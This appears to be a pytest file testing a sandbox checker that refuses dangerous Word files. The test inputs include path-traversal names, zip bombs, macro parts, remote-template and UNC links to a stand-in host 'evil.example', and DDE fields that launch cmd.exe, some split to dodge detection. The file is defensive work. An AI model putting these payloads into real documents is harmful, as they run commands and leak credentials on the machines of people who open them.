"""What the sandbox script accepts and refuses. The virus scan itself is in test_file_sandbox.py."""

import gzip
import io
import time
import zipfile
import zlib
from pathlib import Path

import check_file
import pytest
from check_file import Refused, check_word, definitions_are_fresh

from core import files_for_tests as made

NAMES = {
    "climbs out": "../evil.xml",
    "climbs out inside": "word/../../evil.xml",
    "absolute": "/etc/passwd",
    "drive": "C:/evil.xml",
    "backslash": "word\\evil.xml",
    "control": "word/a\x07.xml",
    "zero": "word/a\x00.xml",
    "empty part": "word//a.xml",
}


@pytest.mark.parametrize("data", [made.word(), made.small_word()], ids=["real", "smallest"])
def test_a_word_file_is_accepted(data: bytes) -> None:
    check_word(data)


XLSX = made.archive({"[Content_Types].xml": b"<Types/>", "xl/workbook.xml": b"<x/>"})


def test_a_chart_an_equation_and_a_drawing_are_accepted() -> None:
    check_word(
        made.small_word(
            {
                "word/embeddings/Microsoft_Excel_Worksheet.xlsx": XLSX,
                "word/embeddings/oleObject1.bin": made.OLE + b"\0" * 600,
                "word/media/image1.emz": gzip.compress(b"drawing" * 100),
            }
        )
    )


TEMPLATE = made.WORD.replace("document.main", "template.main")
REFUSED = {
    "text": (b"just words", "wrong_type"),
    "pdf called word": (made.pdf(), "wrong_type"),
    "another archive": (made.archive({"a.txt": b"a"}), "wrong_type"),
    "a workbook": (XLSX, "wrong_type"),
    "a template": (made.small_word(kind=TEMPLATE), "wrong_type"),
    "old word": (made.OLE + b"\0" * 600, "old_word"),
    "password": (made.locked_word(), "encrypted"),
    "encrypted part": (made.with_encrypted_part(), "encrypted"),
    "macro part": (made.small_word({"word/vbaProject.bin": b"x"}), "macros"),
    "macro type": (
        made.small_word(kind="application/vnd.ms-word.document.macroEnabled.main+xml"),
        "macros",
    ),
    "macro in an old object": (
        made.small_word(
            {"word/embeddings/o.bin": made.OLE + "_VBA_PROJECT".encode("utf-16-le") + b"\0" * 99}
        ),
        "macros",
    ),
    "macro in a workbook inside": (
        made.small_word(
            {
                "word/embeddings/a.xlsx": made.archive(
                    {"[Content_Types].xml": b"<Types/>", "xl/vbaProject.bin": b"x"}
                )
            }
        ),
        "macros",
    ),
    "too many parts": (made.many_parts(5001), "bomb"),
    "small then huge": (made.bomb(), "bomb"),
    "zip inside": (made.small_word({"word/a.zip": made.archive({"a": b"a"})}), "nested"),
    "zip with a false name": (
        made.small_word({"word/media/a.png": made.archive({"a": b"a"})}),
        "nested",
    ),
    "gzip inside": (made.small_word({"word/a.bin": gzip.compress(b"a")}), "nested"),
    "drawing bomb": (
        made.small_word({"word/media/a.emz": gzip.compress(b"\0" * (30 * 1024 * 1024))}),
        "bomb",
    ),
    "archive in a workbook": (
        made.small_word(
            {
                "word/embeddings/a.xlsx": made.archive(
                    {"[Content_Types].xml": b"<Types/>", "xl/embeddings/b.xlsx": XLSX}
                )
            }
        ),
        "nested",
    ),
    "cut short": (made.word()[:-40], "broken"),
    "words after the end": (made.word() + b"more", "broken"),
    "program in front": (b"MZ" + made.word(), "wrong_type"),
    "xml with entities": (
        made.archive(
            {
                "[Content_Types].xml": b'<!DOCTYPE a [<!ENTITY b "c">]>'
                + made.TYPES.format(made.WORD).encode().split(b"?>")[1],
                "word/document.xml": b"<w/>",
            }
        ),
        "broken",
    ),
    **{f"name: {k}": (made.small_word({v: b"x"}), "names") for k, v in NAMES.items()},
}


@pytest.mark.parametrize(("data", "reason"), REFUSED.values(), ids=REFUSED.keys())
def test_a_bad_word_file_is_refused(data: bytes, reason: str) -> None:
    with pytest.raises(Refused) as got:
        check_word(data)
    assert got.value.reason == reason


RELS = (
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="r1" Type="http://x/relationships/{}" Target="{}" TargetMode="{}"/>'
    "</Relationships>"
)


def linked(kind: str, target: str, mode: str = "External") -> bytes:
    return made.small_word(
        {"word/_rels/settings.xml.rels": RELS.format(kind, target, mode).encode()}
    )


@pytest.mark.parametrize(
    ("kind", "target"),
    [
        ("hyperlink", "https://www.udsm.ac.tz/"),
        ("hyperlink", "mailto:amina@example.com"),
        ("image", "https://example.com/logo.png"),
        ("attachedTemplate", "file:///C:\\Users\\Amina\\Templates\\Thesis%20UDSM.dotx"),
        ("attachedTemplate", "D:/Thesis.dotx"),
        ("attachedTemplate", "Thesis.dotx"),
        ("oleObject", "file:///C:/Data/results.xlsx"),
        ("attachedTemplate", "file:///Users/amina/Templates/Thesis.dotx"),
        ("attachedTemplate", "file://localhost/Users/amina/Thesis.dotx"),
        ("attachedTemplate", "/Users/amina/Thesis.dotx"),
    ],
)
def test_ordinary_links_are_accepted(kind: str, target: str) -> None:
    check_word(linked(kind, target))


@pytest.mark.parametrize(
    ("kind", "target"),
    [
        ("attachedTemplate", "https://evil.example/a.dotm"),
        ("attachedTemplate", " HTTP://evil.example/a.dotm"),
        ("attachedTemplate", "file://evil.example/a.dotm"),
        ("attachedTemplate", "file:////evil.example/a.dotm"),
        ("attachedTemplate", "\\\\evil.example\\a.dotm"),
        ("attachedTemplate", " \\\\evil.example\\a.dotm"),
        ("attachedTemplate", "%5C%5Cevil.example%5Ca.dotm"),
        ("attachedTemplate", "//evil.example/a.dotm"),
        ("oleObject", "mhtml:http://evil.example/a.html!x"),
        ("frame", "https://evil.example/"),
        ("subDocument", "https://evil.example/a.docx"),
        ("image", "\\\\evil.example\\a.png"),
        ("hyperlink", "\\\\evil.example\\a"),
        ("hyperlink", "file://evil.example/a"),
        ("attachedTemplate", "ht\ttps://evil.example/a.dotm"),
        ("aFChunk", "page.html"),
    ],
)
def test_a_file_that_loads_from_elsewhere_is_refused(kind: str, target: str) -> None:
    inside = made.archive(
        {
            "[Content_Types].xml": b"<Types/>",
            "xl/_rels/workbook.xml.rels": RELS.format(kind, target, "external").encode(),
        }
    )
    for data in (linked(kind, target), made.small_word({"word/embeddings/a.xlsx": inside})):
        with pytest.raises(Refused) as got:
            check_word(data)
        assert got.value.reason == "remote"


def text(inside: str) -> bytes:
    return made.small_word(
        {"word/footnotes.xml": f'<w:p xmlns:w="w" xmlns:r="r">{inside}</w:p>'.encode()}
    )


def field(*codes: str) -> str:
    """Word often cuts one command into several pieces."""
    pieces = "".join(f"<w:r><w:instrText>{c}</w:instrText></w:r>" for c in codes)
    return (
        f'<w:fldChar w:fldCharType="begin"/>{pieces}<w:fldChar w:fldCharType="separate"/>'
        '<w:t>DDEAUTO is a word</w:t><w:fldChar w:fldCharType="end"/>'
    )


@pytest.mark.parametrize(
    "inside",
    [
        field(" PAGE "),
        field(' TOC \\o "1-3" \\h '),
        field(' INCLUDEPICTURE "https://example.com/a.png" \\* MERGEFORMATINET '),
        field(' HYPERLINK "https://www.udsm.ac.tz/" \\l "top" '),
        field(' LINK Excel.Sheet.12 "C:\\\\Data\\\\a.xlsx" "Sheet1!R1C1:R5C4" \\a \\f 5 '),
        field(" IF ", field(" PAGE "), " = 1 "),
        "<w:t>DDEAUTO</w:t>",
    ],
)
def test_ordinary_fields_are_accepted(inside: str) -> None:
    check_word(text(inside))


@pytest.mark.parametrize(
    "inside",
    [
        field(' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k" '),
        field(" DD", "EAU", "TO x y "),
        field("dde x y"),
        field("DD</w:instrText><w:t>x</w:t><w:instrText>E x y"),
        '<w:fldSimple w:instr=" DDE x y "/>',
        '<w:fldChar w:fldCharType="begin"/><w:instrText>DDE x y</w:instrText>',
        field(' INCLUDETEXT "https://evil.example/a.docx" '),
        field(' INCLUDEPICTURE "\\\\\\\\evil.example\\\\a.png" '),
        field(" INCLUDEPICTURE \\\\\\\\evil.example\\\\a.png "),
        field(' INCLUDEPICTURE "\\\\evil.example\\a.png" '),
        field(' LINK Word.Document.8 "http://evil.example/a.doc" '),
        field(' HYPERLINK "file://evil.example/a" '),
        '<w:fldChar w:fldCharType="begin"/><w:instrText>INCLUDETEXT </w:instrText>'
        + field(" QUOTE 104 116 ")
        + '<w:fldChar w:fldCharType="end"/>',
        '<w:altChunk r:id="r1"/>',
        '<w:subDoc r:id="r1"/>',
    ],
)
def test_a_field_that_loads_from_elsewhere_is_refused(inside: str) -> None:
    with pytest.raises(Refused) as got:
        check_word(text(inside))
    assert got.value.reason == "remote"


def test_a_link_to_click_cannot_be_opened_as_a_template() -> None:
    parts = {
        "word/_rels/settings.xml.rels": RELS.format(
            "hyperlink", "https://evil.example/a.dotm", "External"
        ).encode(),
        "word/settings.xml": b'<w:s xmlns:w="w" xmlns:r="r"><w:attachedTemplate r:id="r1"/></w:s>',
    }
    with pytest.raises(Refused) as got:
        check_word(made.small_word(parts))
    assert got.value.reason == "remote"


def test_a_word_part_must_be_called_xml() -> None:
    types = made.TYPES.format(made.WORD).replace("/word/document.xml", "/word/document.dat")
    with pytest.raises(Refused) as got:
        check_word(made.small_word({"[Content_Types].xml": types.encode()}))
    assert got.value.reason == "names"


@pytest.mark.parametrize("checksum", [zlib.crc32(b"word/plain.xml"), 0])
def test_a_part_with_a_second_name_is_refused(checksum: int) -> None:
    """Python skips a second name with a wrong checksum. Another program may not."""
    info = zipfile.ZipInfo("word/plain.xml")
    second = b"\x01" + checksum.to_bytes(4, "little") + b"word/other.xml"
    info.extra = b"\x75\x70" + len(second).to_bytes(2, "little") + second
    with pytest.raises(Refused) as got:
        check_word(_with(info))
    assert got.value.reason == "names"


def test_the_same_name_twice_and_a_link_are_refused() -> None:
    twice = made.small_word({"WORD/Document.xml": b"<other/>"})
    link = zipfile.ZipInfo("word/link")
    link.external_attr = 0o120777 << 16
    for data in (twice, _with(link)):
        with pytest.raises(Refused) as got:
            check_word(data)
        assert got.value.reason == "names"


def _with(info: zipfile.ZipInfo) -> bytes:
    out = io.BytesIO(made.small_word())
    with zipfile.ZipFile(out, "a") as z:
        z.writestr(info, "/etc/passwd")
    return out.getvalue()


def test_a_part_that_lies_about_its_size_is_refused() -> None:
    data = bytearray(made.small_word({"word/a.xml": b"a" * 1000}))
    at = data.rfind(b"PK\x01\x02")
    data[at + 24 : at + 28] = (10).to_bytes(4, "little")
    with pytest.raises(Refused, match="broken"):
        check_word(bytes(data))


def test_the_total_is_limited_even_when_each_part_is_small(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(check_file, "MOST_UNPACKED", 3000)
    parts = {f"word/{n}.bin": b"a" * 1000 for n in range(2)}
    check_word(made.small_word(parts))
    with pytest.raises(Refused, match="bomb"):
        check_word(made.small_word(parts | {"word/3.bin": b"a" * 1000}))


def _list(folder: Path, name: str, made_at: float) -> None:
    header = f"ClamAV-VDB:01 Jan 2026 07-00 +0000:1:2:90:sum:sign:builder:{int(made_at)}"
    (folder / name).write_bytes(header.ljust(512).encode() + b"rest")


def test_the_virus_list_must_be_there_and_be_new(tmp_path: Path) -> None:
    now, day = time.time(), 86400
    assert not definitions_are_fresh(tmp_path, now)
    _list(tmp_path, "daily.cvd", now - 6.9 * day)
    assert not definitions_are_fresh(tmp_path, now), "The main list is missing"
    _list(tmp_path, "main.cvd", now - 300 * day)
    assert definitions_are_fresh(tmp_path, now)
    _list(tmp_path, "daily.cvd", now - 7.1 * day)
    assert not definitions_are_fresh(tmp_path, now)
    _list(tmp_path, "daily.cvd", now + 2 * day)
    assert not definitions_are_fresh(tmp_path, now), "A date in the future proves nothing"
    (tmp_path / "daily.cvd").write_bytes(b"not a list")
    assert not definitions_are_fresh(tmp_path, now)
    _list(tmp_path, "daily.cld", now)
    assert definitions_are_fresh(tmp_path, now), "The newer of two lists counts"
